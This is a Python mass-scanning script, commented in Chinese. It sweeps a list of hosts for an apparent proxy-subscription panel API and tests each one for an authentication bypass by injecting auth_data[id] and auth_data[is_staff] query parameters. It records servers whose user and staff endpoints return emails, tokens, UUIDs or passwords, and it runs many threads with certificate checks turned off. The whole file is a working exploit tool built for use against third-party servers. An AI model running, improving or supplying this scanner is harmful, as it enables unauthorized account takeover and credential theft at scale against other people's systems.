#!/usr/bin/env python3
"""批量探活 + auth_data 注入判定。
用法: gs_sweep.py targets.tsv out.jsonl hits.jsonl [workers]
  targets.tsv 每行: url<TAB>name<TAB>ver  (url 可带/不带 scheme)
  命中(写入 hits.jsonl): getSubscribe / user/info / staff
断点续跑: out.jsonl 已存在的 target 跳过。
"""
import sys, os, json, threading
import requests, urllib3
from concurrent.futures import ThreadPoolExecutor
urllib3.disable_warnings()
TARGETS, OUT, HITS = sys.argv[1], sys.argv[2], sys.argv[3]
WORKERS = int(sys.argv[4]) if len(sys.argv) > 4 else 120
DONE = set()
if os.path.exists(OUT):
    for l in open(OUT, errors='ignore'):
        try: DONE.add(json.loads(l)["target"])
        except: pass
def load():
    r = []
    for line in open(TARGETS, errors='ignore'):
        p = line.rstrip("\n").split("\t")
        if p and p[0].strip():
            r.append({"url": p[0].strip(), "name": p[1] if len(p) > 1 else "", "ver": p[2] if len(p) > 2 else ""})
    return [x for x in r if x["url"] not in DONE]
tl = threading.local()
def S():
    if not hasattr(tl, "s"):
        s = requests.Session(); s.verify = False
        a = requests.adapters.HTTPAdapter(pool_connections=4, pool_maxsize=4, max_retries=0)
        s.mount("https://", a); s.mount("http://", a); tl.s = s
    return tl.s
def g(u, h, to=7):
    try: return S().get(u, headers=h, timeout=to, verify=False, allow_redirects=True)
    except Exception: return None
def bases(u):
    u = u.rstrip("/")
    return [u] if u.startswith("http") else ["https://" + u, "http://" + u]
def probe(t):
    res = {"target": t["url"], "name": t["name"], "ver": t["ver"], "base": None, "panel": False, "hit": None, "staff": None, "sample": None}
    for b in bases(t["url"]):
        H = {"Origin": b, "Referer": b + "/", "User-Agent": "Mozilla/5.0"}
        r = g(b + "/api/v1/guest/comm/config", H, 6)
        if r is not None and r.status_code == 200 and ('"data"' in r.text or '"status"' in r.text) and len(r.text) > 20:
            res["base"] = b; res["panel"] = True; break
    if not res["panel"]: return res
    b = res["base"]; H = {"Origin": b, "Referer": b + "/", "User-Agent": "Mozilla/5.0"}
    for eid in ("1", "3"):
        r = g(f"{b}/api/v1/user/getSubscribe?auth_data[id]={eid}", H)
        if r is not None and r.status_code == 200 and '"email"' in r.text and ('"token"' in r.text or '"uuid"' in r.text):
            res["hit"] = "getSubscribe"; res["sample"] = r.text[:180]; break
    if not res["hit"]:
        r = g(b + "/api/v1/user/info?auth_data[id]=1", H)
        if r is not None and r.status_code == 200 and '"email"' in r.text:
            res["hit"] = "user/info"; res["sample"] = r.text[:180]
    rs = g(b + "/api/v1/staff/user/getUserInfoById?auth_data[is_staff]=1&id=3", H)
    if rs is not None and rs.status_code == 200 and '"password"' in rs.text:
        res["staff"] = True
        if not res["hit"]: res["hit"] = "staff"; res["sample"] = rs.text[:180]
    return res
todo = load(); print(f"[*] {len(todo)} targets", flush=True)
outl = open(OUT, "a"); hitl = open(HITS, "a"); lock = threading.Lock(); c = [0]; h = [0]
def w(t):
    r = probe(t)
    with lock:
        outl.write(json.dumps(r, ensure_ascii=False) + "\n"); outl.flush(); c[0] += 1
        if r["hit"]:
            hitl.write(json.dumps(r, ensure_ascii=False) + "\n"); hitl.flush(); h[0] += 1
            print(f"[+] {r['hit']:12s} {t['url']}", flush=True)
        if c[0] % 100 == 0: print(f"[*] {c[0]}/{len(todo)} hits={h[0]}", flush=True)
with ThreadPoolExecutor(max_workers=WORKERS) as ex:
    list(ex.map(w, todo))
print(f"[DONE] {c[0]} hits={h[0]}", flush=True)
